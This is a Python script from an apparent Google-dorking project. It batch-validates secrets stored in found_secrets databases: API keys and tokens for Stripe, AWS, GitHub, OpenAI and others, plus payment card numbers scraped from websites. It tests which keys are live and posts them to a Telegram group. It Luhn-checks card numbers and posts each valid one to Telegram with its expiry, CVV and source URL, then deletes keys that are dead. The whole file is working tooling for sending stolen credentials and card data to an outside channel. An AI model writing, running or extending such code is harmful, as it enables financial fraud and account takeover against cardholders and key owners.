#!/usr/bin/env python3
"""Batch-validate found_secrets across ALL databases.

Usage:
    python3 scripts/validate_found_secrets.py [--concurrency 3] [--dry-run]

- Scans dorker.db, dorker_cards.db, dorker_scanner.db
- Uses the stored secret_type directly (no accidental regex re-matching)
- Normalises type names where the DB value differs from the validator key
- Validates keys that have a validator → posts live to Telegram, deletes dead
- Luhn-checks card PANs and posts valid ones directly to Telegram
"""
import argparse
import asyncio
import logging
import os
import sqlite3
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(__file__)))

try:
    from dotenv import load_dotenv
    load_dotenv(os.path.join(os.path.dirname(os.path.dirname(__file__)), ".env"))
except ImportError:
    pass

from key_validator import KeyValidator
from reporter import TelegramReporter
from config_v3 import DorkerConfig
from persistence import DorkerDB

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger("validate_secrets")

# Map DB secret_type → validator key name (where they differ)
TYPE_NORMALIZATION = {
    "sendgrid_key":      "sendgrid",
    "sendgrid":          "sendgrid",
    "github_token":      "github_token",
    "github_pat":        "github_pat",
    "github_oauth":      "github_oauth",
    "gcp_key":           "google_api",
    "gcp_oauth_client":  "google_api",
    "telegram_bot":      "telegram_bot",
    "discord_bot":       "discord_bot",
    "discord_webhook":   "discord_bot",
    "slack_bot":         "slack_bot",
    "slack_token":       "slack_bot",
    "slack_webhook":     "slack_user",
    "shopify_token":     "shopify_token",
    "stripe_sk":         "stripe_sk",
    "stripe_sk_test":    "stripe_sk_test",
    "stripe_rk":         "stripe_rk",
    "stripe_pk":         "stripe_pk",
    "stripe_pk_test":    "stripe_pk_test",
    "checkout_sk":       "checkout_sk",
    "openai_key":        "openai_key",
    "anthropic_key":     "anthropic_key",
    "twilio_sid":        "twilio_sid",
    "mailgun":           "mailgun",
    "aws_access":        "aws_access",
    "square_access":     "square_access",
    "razorpay_key":      "razorpay_key",
    "paypal_client":     "paypal_client",
    "braintree_token":   "braintree_token",
}

# Card PAN types — post directly (Luhn check), no API validation
CARD_TYPES = frozenset({
    "visa_pan", "mastercard_pan", "amex_pan", "discover_pan",
    "diners_pan", "jcb_pan", "unionpay_pan", "visa_card",
})

DATABASES = ["dorker.db", "dorker_cards.db", "dorker_scanner.db"]


def _luhn_ok(number: str) -> bool:
    n = [int(c) for c in number if c.isdigit()]
    if not (13 <= len(n) <= 19):
        return False
    total = 0
    for i, d in enumerate(reversed(n)):
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    return total % 10 == 0


async def validate_loop(concurrency: int, dry_run: bool):
    config = DorkerConfig()
    base_dir = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))

    reporter = TelegramReporter(
        bot_token=config.telegram_bot_token,
        chat_id=config.telegram_group_id or config.telegram_chat_id,
    ) if not dry_run else None

    main_db = DorkerDB(config.sqlite_db_path)
    kv = KeyValidator(config=config, reporter=reporter, db=main_db)
    kv.concurrent = concurrency
    kv._sem = asyncio.Semaphore(concurrency)

    validatable = set(kv._validators.keys())
    total_live = total_dead = total_cards = total_skip = 0

    for dbfile in DATABASES:
        dbpath = os.path.join(base_dir, dbfile)
        if not os.path.exists(dbpath):
            logger.info(f"Skipping missing DB: {dbfile}")
            continue

        logger.info(f"\n{'='*55}\nScanning: {dbfile}\n{'='*55}")
        conn = sqlite3.connect(dbpath)
        conn.row_factory = sqlite3.Row

        try:
            rows = conn.execute(
                "SELECT id, url, secret_type, value FROM found_secrets ORDER BY id DESC"
            ).fetchall()
        except Exception as e:
            logger.warning(f"  Can't read found_secrets from {dbfile}: {e}")
            conn.close()
            continue

        logger.info(f"  {len(rows)} rows to inspect")

        sem = asyncio.Semaphore(concurrency)

        async def _process_card(row, conn_ref):
            nonlocal total_cards, total_skip
            val = (row["value"] or "").strip()
            # Support pipe-separated format: pan|expiry|cvv (set by secret_extractor)
            parts = val.split("|")
            pan_raw = parts[0]
            expiry  = parts[1].strip() if len(parts) > 1 else ""
            cvv     = parts[2].strip() if len(parts) > 2 else ""
            digits = "".join(c for c in pan_raw if c.isdigit())
            if _luhn_ok(digits):
                if reporter and not dry_run:
                    try:
                        lines = [
                            f"💳 <b>CARD NUMBER FOUND</b>",
                            f"Type: <b>{row['secret_type']}</b>",
                            f"Number: <code>{digits}</code>",
                        ]
                        if expiry:
                            lines.append(f"Expiry: <code>{expiry}</code>")
                        if cvv:
                            lines.append(f"CVV: <code>{cvv}</code>")
                        lines.append(f"Source: <code>{(row['url'] or '')[:120]}</code>")
                        async with sem:   # same semaphore — no burst flood
                            msg = await reporter.send_message("\n".join(lines))
                        if msg is not None:   # None = reporter failed after retries
                            total_cards += 1
                            logger.info(f"  CARD: {row['secret_type']} {digits[:6]}**** exp={expiry or 'N/A'} cvv={cvv or 'N/A'}")
                            return
                        else:
                            logger.debug(f"  Card send returned None (rate limit?) — skipping")
                    except Exception as e:
                        logger.debug(f"  Card post error: {e}")
            total_skip += 1

        async def _process_key(row, conn_ref):
            nonlocal total_live, total_dead, total_skip
            sid = row["id"]
            stype = row["secret_type"] or ""
            val = (row["value"] or "").strip()
            url = row["url"] or ""

            validator_type = TYPE_NORMALIZATION.get(stype)
            if not validator_type or validator_type not in validatable:
                total_skip += 1
                return

            logger.info(f"  Checking {stype} (as {validator_type}) id={sid}")
            try:
                async with sem:
                    result = await kv.validate_and_report(validator_type, val, url)
            except Exception as e:
                logger.debug(f"  Validate error id={sid}: {e}")
                total_skip += 1
                return

            if result.is_live is True:
                logger.info(f"  ✅ LIVE: {stype} id={sid}")
                total_live += 1
            elif result.is_live is False:
                logger.info(f"  🗑️  DEAD: {stype} id={sid} — purging")
                if not dry_run:
                    try:
                        conn_ref.execute("DELETE FROM found_secrets WHERE id=?", (sid,))
                        conn_ref.commit()
                    except Exception as e:
                        logger.debug(f"  Delete error: {e}")
                total_dead += 1
            else:
                total_skip += 1

        tasks = []
        for row in rows:
            stype = row["secret_type"] or ""
            val = (row["value"] or "").strip()
            if not val or len(val) < 8:
                total_skip += 1
                continue
            if stype in CARD_TYPES:
                tasks.append(_process_card(row, conn))
            else:
                tasks.append(_process_key(row, conn))

        await asyncio.gather(*tasks)
        conn.close()

    # Final summary
    logger.info(
        f"\n{'='*55}\n"
        f"DONE  live={total_live}  dead_purged={total_dead}  "
        f"cards_posted={total_cards}  skipped={total_skip}\n"
        f"{'='*55}"
    )
    if reporter and not dry_run and (total_live + total_dead + total_cards) > 0:
        try:
            await reporter.send_message(
                f"🧹 <b>Backfill Validation Complete</b>\n"
                f"✅ Live keys: {total_live}\n"
                f"🗑️ Dead purged: {total_dead}\n"
                f"💳 Cards posted: {total_cards}"
            )
        except Exception:
            pass

    await kv.close()


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--concurrency", type=int, default=3)
    parser.add_argument("--dry-run", action="store_true",
                        help="Validate but don't post to Telegram or delete rows")
    args = parser.parse_args()
    asyncio.run(validate_loop(args.concurrency, args.dry_run))


if __name__ == "__main__":
    main()
